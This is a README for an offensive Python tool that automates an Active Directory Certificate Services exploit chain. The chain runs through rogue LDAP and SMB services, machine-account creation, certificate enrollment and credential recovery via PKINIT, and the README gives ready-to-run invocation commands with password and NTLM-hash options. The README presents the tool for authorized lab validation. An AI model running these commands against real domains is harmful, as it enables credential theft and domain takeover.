# MORRIGAN-ADCS

[![GitHub Stars](https://img.shields.io/github/stars/araizcorp/MORRIGAN-ADCS?style=for-the-badge&color=eab308&label=Stars)](https://github.com/araizcorp/MORRIGAN-ADCS/stargazers)

**MORRIGAN-ADCS** is a single-file operator edition for validating the CVE-2026-54121 AD CS CDC-redirect chain in authorized Active Directory laboratories.

It combines the protocol engine and the complete validation workflow in one Python script. No separate PoC file is downloaded or executed at runtime. MORRIGAN adds environment diagnostics, guarded execution, private artifact handling, sanitized evidence and an AraizCorp command-line interface.

> Use this project only in systems you own or have explicit permission to test. It can create an Active Directory computer account and recover reusable credential material.

![MORRIGAN preflight](assets/preflight.png)

## Features

- Single-file Python implementation
- LDAP and LDAPS authentication
- Password and NTLM-hash authentication
- Automatic discovery of the CA and target domain controller
- Optional explicit CA, listener, target account and certificate template
- Automatic machine-account creation or reuse of an existing account
- Integrated rogue LDAP and LSA/SMB services
- Certificate enrollment over ICPR
- PKINIT authentication and credential extraction
- Dependency, privilege, network and local-port preflight
- Non-destructive discovery with `--dry-run`
- Hidden password prompt when `-p` is omitted
- Recovered secrets hidden by default
- Private PFX output directory and sanitized JSON evidence
- Debug diagnostics for troubleshooting protocol stages

## Requirements

- Linux; Kali Linux is recommended
- Python 3.10 or newer
- Root privileges to bind local TCP ports 389 and 445
- Network access to the target DC and CA
- An authorized AD CS laboratory matching the vulnerable conditions

Install the Python dependencies:

```bash
python3 -m pip install impacket cryptography asn1crypto pycryptodomex pyasn1
```

## Preflight

Check dependencies, privileges, target connectivity, callback selection and local port availability:

```bash
sudo python3 morrigan_adcs.py --check \
  -d lab.local \
  -u operator \
  --dc-ip 10.10.10.10 \
  --listener 10.10.14.20
```

Preflight confirms that the environment is ready. It does **not** prove that the target is vulnerable.

## Dry run

Authenticate and perform infrastructure discovery without creating a computer account, starting rogue services or requesting a certificate:

```bash
sudo python3 morrigan_adcs.py \
  -d lab.local \
  -u operator \
  --dc-ip 10.10.10.10 \
  --listener 10.10.14.20 \
  --dry-run
```

## Validation run

Omit `-p` to enter the password through a hidden prompt:

```bash
sudo python3 morrigan_adcs.py \
  -d lab.local \
  -u operator \
  --dc-ip 10.10.10.10 \
  --listener 10.10.14.20 \
  --json-out morrigan-evidence/result.json
```

MORRIGAN asks for confirmation using `[y/N]`. Use `--yes` only for an already authorized, non-interactive laboratory run.

Password authentication can also be supplied explicitly, although this may expose it through shell history and the process list:

```bash
sudo python3 morrigan_adcs.py \
  -d lab.local \
  -u operator \
  -p 'LAB_PASSWORD' \
  --dc-ip 10.10.10.10 \
  --listener 10.10.14.20
```

NTLM authentication:

```bash
sudo python3 morrigan_adcs.py \
  -d lab.local \
  -u operator \
  -H ':NT_HASH' \
  --dc-ip 10.10.10.10 \
  --listener 10.10.14.20
```

## Successful laboratory validation

The following redacted capture demonstrates a completed authorized run: CA/DC discovery, machine-account creation, rogue services, certificate enrollment, PKINIT and credential recovery.

![MORRIGAN completed chain](assets/chain-success.png)

The screenshot was captured during an earlier build that required typing `AUTHORIZED`; current builds use the simpler `[y/N]` confirmation.

## Artifacts and evidence

By default, sensitive artifacts are written beneath:

```text
morrigan-evidence/
```

Typical output includes:

- A PFX certificate for the validated identity
- A Kerberos credential cache
- An optional sanitized JSON execution summary

Credential material is redacted from terminal output unless `--show-secrets` is supplied. Keep generated PFX and ccache files private and never commit them to Git.

Recommended `.gitignore` entries:

```gitignore
morrigan-evidence/
*.pfx
*.ccache
*.kirbi
result.json
__pycache__/
*.pyc
```

## Useful options

```text
--check                 Run environment diagnostics only
--dry-run               Stop after authenticated discovery
--yes                   Skip the interactive y/N confirmation
--force                 Continue after failed preflight checks
--json-out PATH         Write sanitized JSON evidence
--output-dir PATH       Select the private artifact directory
--show-secrets          Display recovered material in the terminal
--ca-ip IP              Set the CA address explicitly
--ca NAME               Set the CA name explicitly
--target-san ACCOUNT$   Select the computer identity to validate
--template NAME         Select the certificate template
--computer-name NAME    Reuse an existing machine account
--computer-pass VALUE   Password for the existing machine account
--computer-hash VALUE   NT hash for the existing machine account
--use-ldap              Use LDAP/389 instead of LDAPS/636
--debug                 Show detailed protocol diagnostics
```

## Operational notes

- Local ports 389 and 445 must be free.
- The callback address must be reachable from the CA/DC.
- A successful run may leave the generated machine account in Active Directory.
- Do not publish recovered hashes, passwords, PFX files, ccache files or challenge flags.
- Run `--check` again after changing VPN interfaces or callback addresses.

## Attribution

The CVE-2026-54121 CDC-redirect technique and the original public CertiGhost research were published by **@h0j3n** and **@aniqfakhrul**:

- <https://github.com/aniqfakhrul/CVE-2026-54121>

MORRIGAN-ADCS is an AraizCorp operator-focused refactor and integration built around that public research. The preflight system, guarded workflow, artifact management, evidence output, secret-handling defaults and AraizCorp interface are project-specific additions. Attribution must be preserved in redistributed versions.

## Disclaimer

This project is provided for controlled security research, defensive validation and authorized training environments. You are responsible for obtaining permission and complying with applicable laws and platform rules.

---

**AraizCorp Offensive Security**  
Authorized laboratories only.

> If MORRIGAN-ADCS helped you in your assessment or lab, consider leaving a ⭐ on GitHub.
